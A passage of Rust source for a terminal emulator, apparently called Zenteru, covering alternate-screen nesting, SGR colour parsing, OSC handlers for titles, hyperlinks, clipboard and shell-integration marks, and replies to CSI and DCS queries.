                row.cells[cols - 1] = blank;
            }
        } else if !blank.is_default() {
            // The row ends before the cursor: only the colour of the blanks shows.
            row.cells.pad_to(x);
            row.cells.resize(x + n, blank);
        }
        self.cursor.pending_wrap = false;
    }

    fn delete_chars(&mut self, n: usize) {
        let (x, y) = (self.cursor.x, self.cursor.y);
        let a = self.erase_attrs();
        self.split_wide(y, x);
        let cols = self.cols;
        let n = n.min(cols - x);
        self.split_wide(y, x + n);
        let row = &mut self.grid()[y];
        let stored = row.cells.len();
        if x < stored {
            row.cells.drain(x..(x + n).min(stored));
        }
        // The blanks that come in at the right margin have the erase colour.
        let blank = Cell::blank(&a);
        if !blank.is_default() {
            row.cells.pad_to(cols - n);
            row.cells.resize(cols, blank);
        }
        self.cursor.pending_wrap = false;
    }

    fn save_cursor(&mut self) {
        let i = self.alt_active as usize;
        self.saved[i] = Saved { cursor: self.cursor.clone(), origin: self.modes.origin, charsets: self.charsets, gl: self.gl };
    }

    fn restore_cursor(&mut self) {
        let i = self.alt_active as usize;
        let s = self.saved[i].clone();
        self.cursor = s.cursor;
        self.cursor.x = self.cursor.x.min(self.cols - 1);
        self.cursor.y = self.cursor.y.min(self.rows - 1);
        self.modes.origin = s.origin;
        self.charsets = s.charsets;
        self.gl = s.gl;
    }

    /// Switch to the alternate screen.
    ///
    /// Asked for while it is already up, a full-screen program has started
    /// inside another one that never left it (Claude Code opening an editor
    /// it takes for a GUI one, say). The outer program's screen is then set
    /// aside and put back when the inner one leaves (`leave_alt`), so the
    /// outer program finds what it drew. Dropping to the primary screen
    /// instead would leave it drawing over the shell's old output until
    /// something made it repaint everything, such as resizing the window.
    fn enter_alt(&mut self, save: bool, clear: bool) {
        if self.alt_active {
            // Nothing to set aside when the screen is empty, or when the
            // program asking is the one that just got it back and is
            // starting over (it thinks it is on the primary screen, and
            // will leave only once): that is a plain clear, as in xterm.
            let own = self.alt_restored.take().is_some_and(|f| f == fingerprint(&self.alt));
            let empty = self.alt.iter().all(|r| r.used() == 0);
            if !own && !empty && self.alt_stack.len() < MAX_ALT_DEPTH {
                self.alt_stack.push(AltFrame {
                    rows: self.alt.clone(),
                    cols: self.cols,
                    cursor: self.cursor.clone(),
                    saved: self.saved[1].clone(),
                    region: (self.top, self.bottom),
                });
            }
            if save {
                self.save_cursor();
            }
        } else {
            if save {
                self.save_cursor();
            }
            self.alt_active = true;
            self.alt_saved_cursor = save;
            self.display_offset = 0;
        }
        if clear {
            for row in &mut self.alt {
                row.clear(self.cols, &Attrs::default());
            }
        }
    }

    /// Leave the alternate screen: back to the outer program's screen if
    /// one was set aside, to the primary screen otherwise.
    fn leave_alt(&mut self, restore: bool) {
        if !self.alt_active {
            return;
        }
        if let Some(f) = self.alt_stack.pop() {
            let (cols, rows) = (self.cols, self.rows);
            let same_size = f.rows.len() == rows && f.cols == cols;
            self.alt = f.rows;
            self.alt.truncate(rows);
            self.alt.resize(rows, Row::new(cols, &Attrs::default()));
            for r in &mut self.alt {
                r.resize(cols);
            }
            self.cursor = f.cursor;
            if self.cursor.x >= cols || self.cursor.y >= rows {
                self.cursor.x = self.cursor.x.min(cols - 1);
                self.cursor.y = self.cursor.y.min(rows - 1);
                self.cursor.pending_wrap = false;
            }
            self.saved[1] = f.saved;
            (self.top, self.bottom) = if same_size { f.region } else { (0, rows - 1) };
            self.alt_restored = Some(fingerprint(&self.alt));
            return;
        }
        self.alt_active = false;
        self.alt_restored = None;
        if restore {
            self.restore_cursor();
        }
    }

    /// A shell prompt is starting while the alternate screen is up: the
    /// program that asked for it is gone without giving it back (killed, an
    /// ssh connection that dropped). Go back to the primary screen, where
    /// the prompt belongs, instead of staying stuck on a dead program.
    fn abandon_alt(&mut self) {
        if self.alt_active {
            self.alt_stack.clear();
            let restore = self.alt_saved_cursor;
            self.leave_alt(restore);
            // Its scroll region died with it: left in place, the shell's
            // output would scroll inside it and never clear the rows outside.
            self.top = 0;
            self.bottom = self.rows - 1;
            self.modes.origin = false;
            self.modes.autowrap = true;
            self.modes.reverse_video = false;
        }
    }

    /// The command has ended and the shell is back. What a program turns on
    /// for its own input and drawing ends with it, also when it had no
    /// chance to turn it off (killed, an ssh connection that dropped while
    /// the Mac slept): left on, every move of the mouse is typed into the
    /// shell as escape codes, and the cursor stays hidden. The shell turns on
    /// what it wants itself (`?2004`, `?1`) once it reads the next line.
    /// Matters of taste that a command may have been run to set stay: the
    /// cursor's shape and blinking, line wrap.
    fn drop_program_modes(&mut self) {
        let m = &mut self.modes;
        m.mouse = MouseMode::Off;
        m.mouse_sgr = false;
        m.focus_events = false;
        m.app_cursor = false;
        m.app_keypad = false;
        m.bracketed_paste = false;
        m.sync_output = false;
        m.insert = false;
        m.newline = false;
        m.cursor_visible = true;
        self.charsets = Default::default();
        self.gl = 0;
    }

    fn reset(&mut self) {
        let (c, r, px, limit) = (self.cols, self.rows, self.cell_px, self.scrollback_limit);
        let sb = std::mem::take(&mut self.scrollback);
        let dropped = self.dropped;
        // Answers and events from earlier in the same read are still owed.
        let (responses, events) = (std::mem::take(&mut self.responses), std::mem::take(&mut self.events));
        // The scrollback is kept, and its cells name their hyperlinks by
        // id: the table stays with it, or the next link written would
        // take id 1 and old text would point at it.
        let links = (std::mem::take(&mut self.links), std::mem::take(&mut self.link_ids));
        // User variables stay too: the app keeps what it was told of them,
        // so forgetting them here would make room for as many again.
        let vars = std::mem::take(&mut self.user_vars);
        // The salt generator carries on: no need to read /dev/urandom again.
        *self = Terminal::seeded(c, r, self.rng);
        self.user_vars = vars;
        self.scrollback = sb;
        self.scrollback_limit = limit;
        self.dropped = dropped;
        self.cell_px = px;
        self.responses = responses;
        self.events = events;
        (self.links, self.link_ids) = links;
    }

    /// The id of a hyperlink target, new or known; 0 (no link) for what
    /// is not a URI: too long, or with control characters in it.
    fn link_id(&mut self, uri: &str) -> u16 {
        if uri.len() > MAX_LINK_LEN || uri.chars().any(char::is_control) {
            return 0;
        }
        if let Some(&id) = self.link_ids.get(uri) {
            return id;
        }
        if self.links.len() >= MAX_LINKS {
            self.collect_links();
        }
        let uri: Arc<str> = Arc::from(uri);
        self.links.push(uri.clone());
        let id = self.links.len() as u16;
        self.link_ids.insert(uri, id);
        id
    }

    /// The link table is full: keep the targets that cells still name,
    /// under new ids, and free the rest. A cell never comes out naming a
    /// target other than the one it was written with (emptying the table
    /// did that: old text then opened whatever was written next). With
    /// more than half of the table still in use the cells lose their
    /// links instead, so this stays rare however links are produced.
    fn collect_links(&mut self) {
        let mut used = vec![false; self.links.len() + 1];
        self.each_link(|id| {
            if let Some(u) = used.get_mut(*id as usize) {
                *u = true;
            }
        });
        let keep = used.iter().filter(|u| **u).count() <= MAX_LINKS / 2;
        let mut remap = vec![0u16; used.len()];
        self.link_ids.clear();
        for (i, uri) in std::mem::take(&mut self.links).into_iter().enumerate() {
            if keep && used[i + 1] {
                self.links.push(uri.clone());
                remap[i + 1] = self.links.len() as u16;
                self.link_ids.insert(uri, self.links.len() as u16);
            }
        }
        self.each_link(|id| *id = remap.get(*id as usize).copied().unwrap_or(0));
    }

    /// Every place a hyperlink id is held: cells on and off screen, and
    /// the attributes text is written with.
    fn each_link(&mut self, mut f: impl FnMut(&mut u16)) {
        let rows = self.scrollback.iter_mut().chain(&mut self.primary).chain(&mut self.alt).chain(self.alt_stack.iter_mut().flat_map(|a| a.rows.iter_mut()));
        for cell in rows.flat_map(|r| r.cells.iter_mut()) {
            if cell.link != 0 {
                f(&mut cell.link);
            }
        }
        let cursors = [&mut self.cursor].into_iter().chain(self.saved.iter_mut().map(|s| &mut s.cursor)).chain(self.alt_stack.iter_mut().flat_map(|a| [&mut a.cursor, &mut a.saved.cursor]));
        for c in cursors {
            f(&mut c.attrs.link);
        }
    }

    fn respond(&mut self, s: &str) {
        // Whole replies or none: half of one would leave a string open.
        if self.responses.len() + s.len() <= MAX_REPLIES {
            self.responses.extend_from_slice(s.as_bytes());
        }
    }

    /// Queue an event for the app. The queue is read once a tick, or not
    /// for a while (a modal dialog, a window being dragged), and output
    /// can raise events as fast as it arrives: it holds a bounded number,
    /// and one each of the kinds of which only the latest counts.
    fn event(&mut self, e: Event) {
        match &e {
            Event::Bell if matches!(self.events.last(), Some(Event::Bell)) => return,
            Event::Title(_) => self.events.retain(|x| !matches!(x, Event::Title(_))),
            Event::Cwd(_) => self.events.retain(|x| !matches!(x, Event::Cwd(_))),
            Event::Clipboard(_) => self.events.retain(|x| !matches!(x, Event::Clipboard(_))),
            // The first answers whoever waits for it; a later one has nobody.
            Event::Completions(_) if self.events.iter().any(|x| matches!(x, Event::Completions(_))) => return,
            // The app passes each phase change on to plugins together with
            // the command line, so ten bytes of mark become kilobytes of
            // event. A flood of marks keeps only its last few changes.
            Event::Prompt(_) if self.events.iter().filter(|x| matches!(x, Event::Prompt(_))).count() >= MAX_PROMPT_EVENTS => {
                if let Some(first) = self.events.iter().position(|x| matches!(x, Event::Prompt(_))) {
                    self.events.remove(first);
                }
            }
            _ => {}
        }
        if self.events.len() < MAX_EVENTS {
            self.events.push(e);
        }
    }

    fn set_mode(&mut self, private: bool, mode: u16, on: bool) {
        if !private {
            match mode {
                4 => self.modes.insert = on,
                20 => self.modes.newline = on,
                _ => {}
            }
            return;
        }
        match mode {
            1 => self.modes.app_cursor = on,
            5 => self.modes.reverse_video = on,
            6 => {
                self.modes.origin = on;
                self.set_x(0);
                self.set_y(0);
            }
            7 => self.modes.autowrap = on,
            12 => self.modes.cursor_blink = on,
            25 => self.modes.cursor_visible = on,
            9 | 1000 => self.modes.mouse = if on { MouseMode::Click } else { MouseMode::Off },
            1002 => self.modes.mouse = if on { MouseMode::Drag } else { MouseMode::Off },
            1003 => self.modes.mouse = if on { MouseMode::Motion } else { MouseMode::Off },
            1004 => self.modes.focus_events = on,
            1006 => self.modes.mouse_sgr = on,
            1007 => self.modes.alt_scroll = on,
            47 | 1047 => {
                if on {
                    self.enter_alt(false, mode == 1047)
                } else {
                    if mode == 1047 {
                        for row in &mut self.alt {
                            row.clear(self.cols, &Attrs::default());
                        }
                    }
                    self.leave_alt(false)
                }
            }
            1048 => {
                if on {
                    self.save_cursor()
                } else {
                    self.restore_cursor()
                }
            }
            1049 => {
                if on {
                    self.enter_alt(true, true)
                } else {
                    self.leave_alt(true)
                }
            }
            66 => self.modes.app_keypad = on,
            2004 => self.modes.bracketed_paste = on,
            2026 => self.modes.sync_output = on,
            _ => {}
        }
    }

    fn mode_state(&self, private: bool, mode: u16) -> u8 {
        let b = |v: bool| if v { 1 } else { 2 };
        if !private {
            return match mode {
                4 => b(self.modes.insert),
                20 => b(self.modes.newline),
                _ => 0,
            };
        }
        match mode {
            1 => b(self.modes.app_cursor),
            5 => b(self.modes.reverse_video),
            6 => b(self.modes.origin),
            7 => b(self.modes.autowrap),
            12 => b(self.modes.cursor_blink),
            25 => b(self.modes.cursor_visible),
            1000 => b(self.modes.mouse == MouseMode::Click),
            1002 => b(self.modes.mouse == MouseMode::Drag),
            1003 => b(self.modes.mouse == MouseMode::Motion),
            1004 => b(self.modes.focus_events),
            1006 => b(self.modes.mouse_sgr),
            1049 | 1047 | 47 => b(self.alt_active),
            2004 => b(self.modes.bracketed_paste),
            2026 => b(self.modes.sync_output),
            _ => 0,
        }
    }

    fn sgr(&mut self, params: &Params) {
        if params.is_empty() {
            self.cursor.attrs = Attrs { link: self.cursor.attrs.link, ..Attrs::default() };
            return;
        }
        let a = &mut self.cursor.attrs;
        let mut groups = params.groups();
        while let Some(g) = groups.next() {
            match g[0] {
                0 => *a = Attrs { link: a.link, ..Attrs::default() },
                1 => a.flags |= flags::BOLD,
                2 => a.flags |= flags::DIM,
                3 => a.flags |= flags::ITALIC,
                4 => {
                    a.flags &= !flags::ANY_UNDERLINE;
                    match g.get(1).copied() {
                        Some(0) => {}
                        Some(2) => a.flags |= flags::DOUBLE_UNDERLINE,
                        Some(3) => a.flags |= flags::CURLY_UNDERLINE,
                        _ => a.flags |= flags::UNDERLINE,
                    }
                }
                5 | 6 => a.flags |= flags::BLINK,
                7 => a.flags |= flags::INVERSE,
                8 => a.flags |= flags::HIDDEN,
                9 => a.flags |= flags::STRIKE,
                21 => {
                    a.flags &= !flags::ANY_UNDERLINE;
                    a.flags |= flags::DOUBLE_UNDERLINE
                }
                22 => a.flags &= !(flags::BOLD | flags::DIM),
                23 => a.flags &= !flags::ITALIC,
                24 => a.flags &= !flags::ANY_UNDERLINE,
                25 => a.flags &= !flags::BLINK,
                27 => a.flags &= !flags::INVERSE,
                28 => a.flags &= !flags::HIDDEN,
                29 => a.flags &= !flags::STRIKE,
                n @ 30..=37 => a.fg = Color::Indexed((n - 30) as u8),
                39 => a.fg = Color::Default,
                n @ 40..=47 => a.bg = Color::Indexed((n - 40) as u8),
                49 => a.bg = Color::Default,
                59 => a.ul = Color::Default,
                n @ 90..=97 => a.fg = Color::Indexed((n - 90 + 8) as u8),
                n @ 100..=107 => a.bg = Color::Indexed((n - 100 + 8) as u8),
                n @ (38 | 48 | 58) => {
                    let color = if g.len() > 1 {
                        ext_color(&g[1..], true)
                    } else {
                        // Semicolon form: the colour is in the parameters
                        // that follow (2;r;g;b or 5;n), which are used up.
                        let mut rest = [0u16; 4];
                        let mut len = 0;
                        for g in groups.clone().take(4) {
                            rest[len] = g[0];
                            len += 1;
                        }
                        let used = match rest[..len].first() {
                            Some(2) => 4,
                            Some(5) => 2,
                            Some(_) => MAX_PARAMS,
                            None => 0,
                        };
                        if used > 0 {
                            groups.nth(used - 1);
                        }
                        ext_color(&rest[..len], false)
                    };
                    if let Some(c) = color {
                        match n {
                            38 => a.fg = c,
                            48 => a.bg = c,
                            _ => a.ul = c,
                        }
                    }
                }
                _ => {}
            }
        }
    }

    fn osc_dispatch(&mut self, data: &[u8]) {
        let s = String::from_utf8_lossy(data);
        let (num, rest) = s.split_once(';').unwrap_or((&s, ""));
        match num {
            "0" | "2" => {
                self.title = plain_text(rest, 256);
                self.event(Event::Title(self.title.clone()));
            }
            "1" => {}
            "4" => {
                let parts: Vec<&str> = rest.split(';').collect();
                for pair in parts.chunks(2) {
                    let (Some(i), Some(spec)) = (pair.first().and_then(|i| i.parse::<u8>().ok()), pair.get(1)) else { continue };
                    if *spec == "?" {
                        let c = self.palette[i as usize].unwrap_or_else(|| {
                            rgb3(zenteru_text::palette::current().ansi256(i))
                        });
                        let r = format!("\x1b]4;{i};{}\x1b\\", rgb_spec(c));
                        self.respond(&r);
                    } else if let Some(c) = parse_color(spec) {
                        self.palette[i as usize] = Some(c);
                    }
                }
            }
            "7" => {
                // file://host/path, percent-encoded. A folder on another
                // host (the remote shell's, over ssh) is not this
                // session's: new tabs would start in the local folder of
                // that name, and paths on screen be looked up there.
                let (host, path) = match rest.strip_prefix("file://") {
                    Some(r) => r.find('/').map_or((r, ""), |i| (&r[..i], &r[i..])),
                    None => ("", rest),
                };
                if is_local_host(host) && !path.is_empty() && path.len() <= MAX_CWD {
                    let path = percent_decode(path);
                    self.prompt.cwd = Some(path.clone());
                    self.event(Event::Cwd(path));
                } else {
                    // Whoever reports now is not a shell of this machine
                    // (or this machine has changed its name under a shell
                    // that still uses the old one): the last report no
                    // longer says where the session is. Without one, the
                    // kernel is asked (`Session::cwd`).
                    self.prompt.cwd = None;
                }
            }
            "8" => {
                // OSC 8 ; params ; uri
                let uri = rest.split_once(';').map_or("", |(_, u)| u);
                self.cursor.attrs.link = if uri.is_empty() { 0 } else { self.link_id(uri) };
            }
            "9" => self.event(Event::Notify(String::new(), plain_text(rest, MAX_NOTIFY_BODY))),
            "777" => {
                let mut it = rest.splitn(3, ';');
                if it.next() == Some("notify") {
                    let t = plain_text(it.next().unwrap_or(""), MAX_NOTIFY_TITLE);
                    let b = plain_text(it.next().unwrap_or(""), MAX_NOTIFY_BODY);
                    self.event(Event::Notify(t, b));
                }
            }
            "10" | "11" | "12" => {
                let which = num.parse::<u8>().unwrap();
                if rest == "?" {
                    let theme = zenteru_text::palette::current();
                    let c = match which {
                        10 => self.fg_override.unwrap_or(rgb3(theme.foreground)),
                        11 => self.bg_override.unwrap_or(rgb3(theme.background)),
                        _ => self.cursor_color.unwrap_or(rgb3(theme.cursor)),
                    };
                    let r = format!("\x1b]{which};{}\x1b\\", rgb_spec(c));
                    self.respond(&r);
                } else if let Some(c) = parse_color(rest) {
                    match which {
                        10 => self.fg_override = Some(c),
                        11 => self.bg_override = Some(c),
                        _ => self.cursor_color = Some(c),
                    }
                }
            }
            "104" => {
                if rest.is_empty() {
                    self.palette = [None; 256];
                } else {
                    for i in rest.split(';').filter_map(|i| i.parse::<u8>().ok()) {
                        self.palette[i as usize] = None;
                    }
                }
            }
            "110" => self.fg_override = None,
            "111" => self.bg_override = None,
            "112" => self.cursor_color = None,
            "52" => {
                // Set only; reading the clipboard from the pty is refused.
                if let Some((_, b64)) = rest.split_once(';') {
                    if b64 != "?" {
                        if let Some(bytes) = base64::decode(b64) {
                            self.event(Event::Clipboard(String::from_utf8_lossy(&bytes).into_owned()));
                        }
                    }
                }
            }
            "133" => self.shell_mark(rest),
            "633" => {
                // VS Code shell integration: E;<commandline>
                if let Some(cmd) = rest.strip_prefix("E;") {
                    let cmd = cmd.split(';').next().unwrap_or("");
                    self.prompt.command = Some(unescape_633(cmd).chars().take(MAX_COMMAND).collect());
                    self.prompt.command_fresh = true;
                } else {
                    self.shell_mark(rest);
                }
            }
            "1337" => {
                if let Some(v) = rest.strip_prefix("SetUserVar=") {
                    if let Some((name, b64)) = v.split_once('=') {
                        let value = base64::decode(b64).map(|b| String::from_utf8_lossy(&b).into_owned()).unwrap_or_default();
                        // So many names, each short plain text with a value
                        // of a few kilobytes; a known name can change.
                        let known = self.user_vars.iter().position(|(n, _)| n == name);
                        let fits = name.len() <= MAX_VAR_NAME && !name.chars().any(char::is_control) && value.len() <= MAX_VAR_VALUE;
                        if fits && (known.is_some() || self.user_vars.len() < MAX_USER_VARS) {
                            if let Some(i) = known {
                                self.user_vars.remove(i);
                            }
                            self.user_vars.push((name.to_string(), value.clone()));
                            self.event(Event::UserVar(name.to_string(), value));
                        }
                    }
                } else if let Some(h) = rest.strip_prefix("RemoteHost=") {
                    // iTerm2's integration: user@host, sent with CurrentDir.
                    self.remote_host = !is_local_host(h.rsplit('@').next().unwrap_or(""));
                    if self.remote_host {
                        self.prompt.cwd = None;
                    }
                } else if let Some(p) = rest.strip_prefix("CurrentDir=").filter(|p| !self.remote_host && p.len() <= MAX_CWD) {
                    self.prompt.cwd = Some(p.to_string());
                    self.event(Event::Cwd(p.to_string()));
                } else if let Some(b64) = rest.strip_prefix("ZenteruCompletions=") {
                    if let Some(bytes) = base64::decode(b64) {
                        self.event(Event::Completions(String::from_utf8_lossy(&bytes).into_owned()));
                    }
                }
            }
            _ => {}
        }
    }

    fn shell_mark(&mut self, rest: &str) {
        let mut parts = rest.split(';');
        let kind = parts.next().unwrap_or("");
        // The command is over: at its D, or at the prompt after it when the
        // shell sends no D. Not at every A: a shell may send that again when
        // it redraws its prompt, with modes of its own on by then.
        if kind == "D" || kind == "A" && self.prompt.phase == PromptPhase::Running {
            self.drop_program_modes();
        }
        if kind == "A" {
            self.abandon_alt();
        }
        let base = self.screen_base();
        match kind {
            "A" => {
                let abs = base + self.cursor.y as u64;
                if self.prompt.marks.last() != Some(&abs) {
                    self.prompt.marks.push(abs);
                    if self.prompt.marks.len() > 5000 {
                        self.prompt.marks.remove(0);
                    }
                }
                self.prompt.phase = PromptPhase::Unknown;
                self.prompt.input_start = None;
                self.prompt.command_fresh = false;
            }
            "B" => {
                self.prompt.phase = PromptPhase::Editing;
                self.prompt.input_start = Some(self.cursor_abs());
                self.event(Event::Prompt(PromptPhase::Editing));
            }
            "C" => {
                self.prompt.exit_status = None;
                // (Once per command: a second C with no prompt in between
                // has no new command line to record.)
                if !self.prompt.command_fresh && self.prompt.phase != PromptPhase::Running {
                    self.prompt.command = None;
                    if let Some(start) = self.prompt.input_start {
                        // The cursor has moved past the command line; take
                        // the logical line(s) from the input start.
                        // (as far as a long command line goes, no further:
                        // the mark may be far up, with anything below it)
                        let mut end = start.0;
                        while end - start.0 < self.command_rows() && self.line(end).is_some_and(|r| r.wrapped) {
                            end += 1;
                        }
                        let t = self.text_range(start, (end, self.cols));
                        self.prompt.command = Some(t.trim_end().chars().take(MAX_COMMAND).collect());
                    }
                }
                if std::mem::take(&mut self.prompt.entered) {
                    if let Some(c) = self.prompt.command.clone().filter(|c| !c.is_empty()) {
                        self.event(Event::Ran(c));
                    }
                }
                self.prompt.phase = PromptPhase::Running;
                self.event(Event::Prompt(PromptPhase::Running));
            }
            "D" => {
                self.prompt.exit_status = parts.next().and_then(|s| s.parse().ok());
                self.prompt.phase = PromptPhase::Finished;
                self.event(Event::Prompt(PromptPhase::Finished));
            }
            _ => {}
        }
    }

    /// Jump the view to the previous (`dir < 0`) or next prompt mark.
    pub fn jump_to_prompt(&mut self, dir: i32) {
        let top = self.view_abs(0);
        let target = if dir < 0 {
            self.prompt.marks.iter().rev().find(|&&m| m < top).copied()
        } else {
            self.prompt.marks.iter().find(|&&m| m > top).copied()
        };
        if let Some(m) = target {
            let base = self.screen_base();
            let off = base.saturating_sub(m).min(self.scrollback.len() as u64);
            self.display_offset = off as usize;
            self.generation += 1;
        } else if dir > 0 {
            self.scroll_to_bottom();
        }
    }
}

impl Perform for Terminal {
    fn print(&mut self, c: char) {
        // C1 controls (U+0080..U+009F, two bytes in UTF-8) are not acted
        // on, and they are not text either: on screen they would be
        // invisible cells that every copy of the text carries along.
        if ('\u{80}'..='\u{9f}').contains(&c) {
            return;
        }
        self.print_char(c);
    }

    fn print_ascii(&mut self, run: &[u8]) {
        self.print_run(run);
    }

    fn execute(&mut self, b: u8) {
        match b {
            0x07 => self.event(Event::Bell),
            0x08 => {
                if self.cursor.pending_wrap {
                    self.cursor.pending_wrap = false;
                } else if self.cursor.x > 0 {
                    self.cursor.x -= 1;
                }
            }
            0x09 => {
                let mut x = self.cursor.x + 1;
                while x < self.cols - 1 && !self.tabs[x] {
                    x += 1;
                }
                self.set_x(x.min(self.cols - 1));
            }
            0x0A..=0x0C => {
                self.linefeed();
                if self.modes.newline {
                    self.cursor.x = 0;
                }
            }
            0x0D => self.set_x(0),
            0x0E => self.gl = 1,
            0x0F => self.gl = 0,
            _ => {}
        }
    }

    fn csi(&mut self, p: &Params, inter: &[u8], action: char) {
        let private = inter.first() == Some(&b'?');
        let n = |i| p.get(i, 1) as usize;
        match (inter, action) {
            ([], '@') => self.insert_chars(n(0)),
            ([], 'A') => self.move_rel(-(n(0) as isize)),
            ([], 'B') => self.move_rel(n(0) as isize),
            ([], 'e') => {
                let (lo, hi) = if self.modes.origin { (self.top, self.bottom) } else { (0, self.rows - 1) };
                self.cursor.y = (self.cursor.y + n(0)).clamp(lo, hi);
                self.cursor.pending_wrap = false;
            }
            ([], 'C') | ([], 'a') => {
                let x = self.cursor.x + n(0);
                self.set_x(x)
            }
            ([], 'D') => {
                let x = self.cursor.x.saturating_sub(n(0));
                self.set_x(x)
            }
            ([], 'E') => {
                self.move_rel(n(0) as isize);
                self.set_x(0)
            }
            ([], 'F') => {
                self.move_rel(-(n(0) as isize));
                self.set_x(0)
            }
            ([], 'G') | ([], '`') => self.set_x(n(0) - 1),
            ([], 'H') | ([], 'f') => {
                self.set_y(n(0) - 1);
                self.set_x(n(1) - 1)
            }
            ([], 'I') => {
                // Each tab moves the cursor right until it is at the margin.
                for _ in 0..n(0).min(self.cols) {
                    self.execute(0x09);
                }
            }
            ([], 'J') | ([b'?'], 'J') => self.erase_display(p.raw(0).unwrap_or(0)),
            ([], 'K') | ([b'?'], 'K') => self.erase_line(p.raw(0).unwrap_or(0)),
            ([], 'L') => self.insert_lines(n(0)),
            ([], 'M') => self.delete_lines(n(0)),
            ([], 'P') => self.delete_chars(n(0)),
            ([], 'S') => self.scroll_up(n(0)),
            ([], 'T') => self.scroll_down(n(0)),
            ([], 'X') => {
                let (x, y) = (self.cursor.x, self.cursor.y);
                self.erase_cells(y, x, x + n(0));
                self.cursor.pending_wrap = false;
            }
            ([], 'Z') => {
                for _ in 0..n(0).min(self.cols) {
                    let mut x = self.cursor.x;
                    while x > 0 {
                        x -= 1;
                        if self.tabs[x] {
                            break;
                        }
                    }
                    self.set_x(x);
                }
            }
            ([], 'b') => {
                if let Some(c) = self.last_char {
                    // Past a screenful, every further row of copies only
                    // scrolls an identical row away: the screen and the
                    // cursor repeat with each row's worth. So a huge
                    // count costs a screenful and the remainder, not
                    // 65535 cells written for nine bytes of output.
                    let per_row = (self.cols / char_width(c).max(1)).max(1);
                    let screenful = per_row * self.rows;
                    let n = n(0);
                    let mut left = if n > screenful { screenful + (n - screenful) % per_row } else { n };
                    if (' '..='~').contains(&c) {
                        // As a run of text, a stretch of the row at a time.
                        let run = [c as u8; 256];
                        while left > 0 {
                            let now = left.min(run.len());
                            self.print_run(&run[..now]);
                            left -= now;
                        }
                    }
                    for _ in 0..left {
                        self.print_char(c);
                    }
                }
            }
            ([], 'c') if p.raw(0).unwrap_or(0) == 0 => self.respond("\x1b[?62;22c"),
            ([b'>'], 'c') => self.respond("\x1b[>1;10;0c"),
            ([b'='], 'c') => self.respond("\x1bP!|7A454E54\x1b\\"),
            ([], 'd') => self.set_y(n(0) - 1),
            ([], 'g') => match p.raw(0).unwrap_or(0) {
                0 => {
                    let x = self.cursor.x;
                    self.tabs[x] = false
                }
                3 => self.tabs.iter_mut().for_each(|t| *t = false),
                _ => {}
            },
            ([], 'h') | ([b'?'], 'h') => {
                for g in p.groups() {
                    self.set_mode(private, g[0], true);
                }
            }
            ([], 'l') | ([b'?'], 'l') => {
                for g in p.groups() {
                    self.set_mode(private, g[0], false);
                }
            }
            ([], 'm') => self.sgr(p),
            ([], 'n') => match p.raw(0).unwrap_or(0) {
                5 => self.respond("\x1b[0n"),
                6 => {
                    // The cursor can sit above the top margin with origin
                    // mode on (restored there, or handed back by a nested
                    // alternate screen): that is row 1, not an underflow.
                    let y = if self.modes.origin { self.cursor.y.saturating_sub(self.top) } else { self.cursor.y };
                    let r = format!("\x1b[{};{}R", y + 1, self.cursor.x + 1);
                    self.respond(&r)
                }
                _ => {}
            },
            ([b'?'], 'n') if p.raw(0) == Some(6) => {
                let r = format!("\x1b[?{};{}R", self.cursor.y + 1, self.cursor.x + 1);
                self.respond(&r)
            }
            ([b'!'], 'p') => {
                self.modes = Modes::default();
                self.cursor.attrs = Attrs::default();
                self.top = 0;
                self.bottom = self.rows - 1;
                self.charsets = Default::default();
                self.gl = 0;
            }
            ([b'$'], 'p') | ([b'?', b'$'], 'p') => {
                let m = p.raw(0).unwrap_or(0);
                let v = self.mode_state(private, m);
                let r = format!("\x1b[{}{m};{v}$y", if private { "?" } else { "" });
                self.respond(&r)
            }
            ([b' '], 'q') => self.modes.cursor_style = p.raw(0).unwrap_or(0) as u8,
            ([b'>'], 'q') => {
                let r = format!("\x1bP>|zenteru {}\x1b\\", env!("CARGO_PKG_VERSION"));
                self.respond(&r)
            }
            ([], 'r') => {
                let top = p.get(0, 1) as usize - 1;
                let bottom = (p.get(1, self.rows as u16) as usize).min(self.rows) - 1;
                if top < bottom {
                    self.top = top;
                    self.bottom = bottom;
                    self.set_x(0);
                    self.set_y(0);
                }
            }
            ([], 's') => self.save_cursor(),
            ([], 'u') => self.restore_cursor(),
            ([], 't') => match p.raw(0).unwrap_or(0) {
                14 => {
                    let r = format!(
                        "\x1b[4;{};{}t",
                        self.rows * self.cell_px.1 as usize,
                        self.cols * self.cell_px.0 as usize
                    );
                    self.respond(&r)
                }
                16 => {
                    let r = format!("\x1b[6;{};{}t", self.cell_px.1, self.cell_px.0);
                    self.respond(&r)
                }
                18 => {
                    let r = format!("\x1b[8;{};{}t", self.rows, self.cols);
                    self.respond(&r)
                }
                22 => {
                    if self.title_stack.len() < 32 {
                        self.title_stack.push(self.title.clone());
                    }
                }
                23 => {
                    if let Some(t) = self.title_stack.pop() {
                        self.title = t.clone();
                        self.event(Event::Title(t));
                    }
                }
                _ => {}
            },
            _ => {}
        }
    }

    fn esc(&mut self, inter: &[u8], b: u8) {
        match (inter, b) {
            ([], b'7') => self.save_cursor(),
            ([], b'8') => self.restore_cursor(),
            ([], b'D') => self.linefeed(),
            ([], b'E') => {
                self.linefeed();
                self.cursor.x = 0;
            }
            ([], b'H') => {
                let x = self.cursor.x;
                self.tabs[x] = true;
            }
            ([], b'M') => self.reverse_index(),
            ([], b'c') => self.reset(),
            ([], b'=') => self.modes.app_keypad = true,
            ([], b'>') => self.modes.app_keypad = false,
            ([b'('], c) => self.charsets[0] = if c == b'0' { Charset::DecGraphics } else { Charset::Ascii },
            ([b')'], c) => self.charsets[1] = if c == b'0' { Charset::DecGraphics } else { Charset::Ascii },
            ([b'#'], b'8') => {
                for y in 0..self.rows {
                    for x in 0..self.cols {
                        self.grid()[y].cells[x] = Cell { c: 'E', ..Cell::default() };
                    }
                }
            }
            _ => {}
        }
    }

    fn osc(&mut self, data: &[u8]) {
        self.osc_dispatch(data);
    }

    fn dcs(&mut self, _p: &Params, inter: &[u8], action: char, data: &[u8]) {
        match (inter, action) {
            ([b'$'], 'q') => {
                let r = match data {
                    b"m" => "\x1bP1$r0m\x1b\\".to_string(),
                    b" q" => format!("\x1bP1$r{} q\x1b\\", self.modes.cursor_style),
                    b"r" => format!("\x1bP1$r{};{}r\x1b\\", self.top + 1, self.bottom + 1),
                    _ => "\x1bP0$r\x1b\\".to_string(),
                };
                self.respond(&r);
            }
            ([b'+'], 'q') => {
                // XTGETTCAP: answer the few that matter, refuse the rest.
                // The reply names the capability it is about, and it is
                // read by whatever has the tty next (the shell, after
                // `cat file`): a name is echoed only when it is hex digits,
